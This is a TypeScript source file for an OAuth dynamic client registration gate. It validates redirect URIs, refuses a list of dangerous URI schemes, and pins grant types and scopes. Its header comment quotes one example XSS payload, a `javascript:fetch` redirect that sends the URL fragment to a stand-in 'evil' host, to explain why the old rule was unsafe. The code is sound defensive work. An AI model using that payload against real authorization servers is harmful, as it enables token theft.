// registration-policy.ts — the safe Dynamic Client Registration gate (RFC 7591)
// for the hosted connector. ABSORBED from feature 030's `oauth.ts`, with the two
// Keycloak metadata builders DELETED (the MCP SDK generates metadata now — the
// authorization server is Landfall itself, feature 042 research D1/D2) and the
// redirect rule CORRECTED IN BOTH DIRECTIONS.
//
// ── Why the redirect rule is the load-bearing part of this file ──────────────
//
// 030's rule was:
//
//     if (scheme === 'http') return false;      // refuses ALL http, incl. loopback
//     if (scheme === 'https') return true;
//     return scheme.length > 0;                 // accepts ANY other scheme
//
// Both halves were wrong, in opposite directions:
//
//   • TOO STRICT — refusing `http://127.0.0.1:{port}` refuses the ONLY way a
//     native/desktop application can receive an authorization response.
//     RFC 8252 §7.3 *recommends* loopback redirection precisely because a
//     loopback address is not remotely reachable. Claude desktop and
//     `@modelcontextprotocol/inspector` both use it, so 030 could never have
//     completed a handshake from a desktop client or from the conformance tool.
//     That single line is why 030 was undeliverable.
//
//   • TOO LAX — `return scheme.length > 0` accepts `javascript:`, `data:`,
//     `file:`, `blob:` and `vbscript:`. A registration with
//     `javascript:fetch('https://evil/'+location.hash)` as its redirect target
//     would have been accepted, turning the authorization endpoint into an XSS
//     sink on the authorization server's own origin.
//
// The corrected rule, implemented by {@link isAllowedRedirectUri}:
//
//   | target                                            | verdict |
//   |---------------------------------------------------|---------|
//   | `https://…` any host                              | allow   |
//   | `http://127.0.0.1[:port]`, `http://[::1][:port]`, |         |
//   | `http://localhost[:port]`                         | allow   |
//   | `http://` any other host                          | refuse  |
//   | `com.example.app:/callback` (reverse-DNS scheme)  | allow   |
//   | `javascript:` `data:` `file:` `blob:` `vbscript:` | refuse  |
//   | any other scheme not shaped like reverse-DNS      | refuse  |
//
// Everything else in this file is 030's, unchanged in substance: the policy
// PINS rather than passes through (a crafted request can never widen a client's
// capability) and REFUSES rather than corrects (a wrong request fails loudly).

/** The safe Dynamic Client Registration policy the connector enforces. */
export const SAFE_DCR_POLICY = {
  /** Only a PUBLIC client (no secret) — mobile apps cannot hold a secret. */
  tokenEndpointAuthMethod: 'none' as const,
  /** PKCE with S256 is REQUIRED (validated by the SDK at authorize/token time). */
  codeChallengeMethod: 'S256' as const,
  /** Only authorization-code (+ refresh) — no implicit/password/client-credentials. */
  allowedGrantTypes: ['authorization_code', 'refresh_token'] as const,
  allowedResponseTypes: ['code'] as const,
  /**
   * The connector's OWN scopes. Feature 030 advertised `openid email profile`,
   * which are OIDC scopes belonging to Keycloak; Landfall is the authorization
   * server now and these are the only two things a connection can be granted.
   */
  scopes: ['mcp:read', 'mcp:ack'] as const,
  /** Hosts for which plain `http` is permitted (RFC 8252 §7.3 loopback). */
  loopbackHosts: ['127.0.0.1', 'localhost', '[::1]'] as const,
  /** Schemes refused outright, whatever else the request says. */
  dangerousSchemes: [
    'javascript',
    'data',
    'file',
    'blob',
    'vbscript',
    'about',
    'chrome',
    'chrome-extension',
    'view-source',
    'ws',
    'wss',
    'ftp',
  ] as const,
  /** Upper bound on a single redirect URI, so a registration cannot be a payload. */
  maxRedirectUriLength: 2048,
  /** Upper bound on the number of redirect URIs one client may register. */
  maxRedirectUris: 10,
  /** `client_name` is attacker-controlled text; it is trimmed and capped here. */
  maxClientNameLength: 120,
};

/** The connector's two scopes. `mcp:ack` is the ONE write, and is opt-in. */
export type McpScope = (typeof SAFE_DCR_POLICY.scopes)[number];

/** A client-registration request as received from an MCP client (RFC 7591). */
export interface ClientRegistrationRequest {
  redirect_uris?: unknown;
  token_endpoint_auth_method?: unknown;
  grant_types?: unknown;
  response_types?: unknown;
  client_name?: unknown;
  scope?: unknown;
  [k: string]: unknown;
}

/** The sanitized registration the connector persists. */
export interface SafeClientRegistration {
  redirect_uris: string[];
  token_endpoint_auth_method: 'none';
  grant_types: string[];
  response_types: string[];
  client_name: string;
  scope: string;
}

export type EnforceResult =
  | { ok: true; sanitized: SafeClientRegistration }
  | { ok: false; error: string };

/** True for a host on the user's own device, per RFC 8252 §7.3. */
export function isLoopbackHost(hostname: string): boolean {
  return (SAFE_DCR_POLICY.loopbackHosts as readonly string[]).includes(hostname.toLowerCase());
}

/**
 * A private-use URI scheme, per RFC 8252 §7.1: a reverse-DNS name the
 * application controls (`com.example.app:/callback`). Deliberately narrow —
 * at least two dot-separated labels, lowercase alphanumerics with `-`/`+`,
 * bounded length, and no leading digit — so that nothing shaped like a
 * browser-interpreted scheme can slip through the "not http, not https" gap
 * that feature 030 left wide open.
 */
export function isReverseDnsScheme(scheme: string): boolean {
  if (scheme.length === 0 || scheme.length > 64) return false;
  if ((SAFE_DCR_POLICY.dangerousSchemes as readonly string[]).includes(scheme)) return false;
  // RFC 3986 scheme grammar is ALPHA *( ALPHA / DIGIT / "+" / "-" / "." ), and
  // RFC 8252 additionally wants it to be a domain name the app owns.
  if (!/^[a-z][a-z0-9+-]*(\.[a-z0-9+-]+)+$/.test(scheme)) return false;
  return true;
}

/**
 * The corrected redirect-URI rule (feature 042, research D4 / D16.5;
 * contracts/oauth.md §3). See the file header for the table and for why each
 * half of 030's rule was wrong.
 */
export function isAllowedRedirectUri(uri: string): boolean {
  if (typeof uri !== 'string') return false;
  if (uri.length === 0 || uri.length > SAFE_DCR_POLICY.maxRedirectUriLength) return false;
  // No control characters or whitespace anywhere — `new URL` tolerates some of
  // these by stripping them, which would let a registration and a later
  // comparison disagree about what was registered.
  // eslint-disable-next-line no-control-regex
  if (/[\s\u0000-\u001f\u007f]/.test(uri)) return false;

  let parsed: URL;
  try {
    parsed = new URL(uri);
  } catch {
    return false;
  }

  // RFC 6749 §3.1.2: a redirect endpoint MUST NOT include a fragment.
  if (parsed.hash !== '') return false;

  const scheme = parsed.protocol.replace(/:$/, '').toLowerCase();

  if ((SAFE_DCR_POLICY.dangerousSchemes as readonly string[]).includes(scheme)) return false;

  if (scheme === 'https') {
    // An https target must actually have a host; `https:/foo` does not.
    return parsed.hostname.length > 0;
  }

  if (scheme === 'http') {
    // THE CORRECTION. Loopback on the user's own device only — every other
    // unencrypted target stays refused, exactly as 030 intended.
    return isLoopbackHost(parsed.hostname);
  }

  return isReverseDnsScheme(scheme);
}

/** Trim, strip control characters, and cap the client's self-declared name. */
export function sanitizeClientName(raw: unknown): string {
  if (typeof raw !== 'string') return 'Unnamed application';
  const cleaned = raw
    // eslint-disable-next-line no-control-regex
    .replace(/[\u0000-\u001f\u007f]/g, ' ')
    .replace(/\s+/g, ' ')
    .trim()
    .slice(0, SAFE_DCR_POLICY.maxClientNameLength);
  return cleaned.length > 0 ? cleaned : 'Unnamed application';
}

/**
 * Enforce the safe DCR policy on a registration request. Returns a sanitized
 * registration (public client, PKCE-S256-implied, restricted redirects, pinned
 * grants/response types, connector scopes only) or a rejection.
 *
 * NEVER passes client-supplied auth methods, grant types, or response types
 * through verbatim — it pins them to the safe set, so a malicious request can
 * never widen the client's capability.
 */
export function enforceSafeRegistration(req: ClientRegistrationRequest): EnforceResult {
  // redirect_uris — required, a non-empty bounded array of allowed URIs.
  const rawUris = req.redirect_uris;
  if (!Array.isArray(rawUris) || rawUris.length === 0) {
    return { ok: false, error: 'redirect_uris is required and must be a non-empty array' };
  }
  if (rawUris.length > SAFE_DCR_POLICY.maxRedirectUris) {
    return { ok: false, error: `at most ${SAFE_DCR_POLICY.maxRedirectUris} redirect_uris may be registered` };
  }
  const redirectUris: string[] = [];
  for (const u of rawUris) {
    if (typeof u !== 'string' || !isAllowedRedirectUri(u)) {
      return { ok: false, error: `redirect_uri not allowed: ${String(u)}` };
    }
    redirectUris.push(u);
  }

  // token_endpoint_auth_method — if supplied it MUST be `none` (public client).
  if (
    req.token_endpoint_auth_method !== undefined &&
    req.token_endpoint_auth_method !== SAFE_DCR_POLICY.tokenEndpointAuthMethod
  ) {
    return { ok: false, error: 'only public clients (token_endpoint_auth_method=none) may register' };
  }

  // grant_types — if supplied, must be a subset of the allowed set.
  if (req.grant_types !== undefined) {
    if (!Array.isArray(req.grant_types)) {
      return { ok: false, error: 'grant_types must be an array' };
    }
    for (const g of req.grant_types) {
      if (!SAFE_DCR_POLICY.allowedGrantTypes.includes(g as never)) {
        return { ok: false, error: `grant_type not allowed: ${String(g)}` };
      }
    }
  }

  // response_types — if supplied, must be a subset of the allowed set.
  if (req.response_types !== undefined) {
    if (!Array.isArray(req.response_types)) {
      return { ok: false, error: 'response_types must be an array' };
    }
    for (const r of req.response_types) {
      if (!SAFE_DCR_POLICY.allowedResponseTypes.includes(r as never)) {
        return { ok: false, error: `response_type not allowed: ${String(r)}` };
      }
    }
  }

  // scope — narrowed to the connector's own scopes. An unknown scope is
  // DROPPED rather than refused (a client that asks for `openid` is not
  // hostile, it is guessing), but nothing outside the set is ever granted.
  const requested =
    typeof req.scope === 'string' && req.scope.trim() !== ''
      ? req.scope.split(/\s+/).filter((s) => (SAFE_DCR_POLICY.scopes as readonly string[]).includes(s))
      : [...SAFE_DCR_POLICY.scopes];
  const scopes = requested.length > 0 ? requested : ['mcp:read'];

  return {
    ok: true,
    sanitized: {
      redirect_uris: redirectUris,
      token_endpoint_auth_method: 'none',
      // pin to the full safe set regardless of what was requested
      grant_types: [...SAFE_DCR_POLICY.allowedGrantTypes],
      response_types: [...SAFE_DCR_POLICY.allowedResponseTypes],
      client_name: sanitizeClientName(req.client_name),
      scope: scopes.join(' '),
    },
  };
}
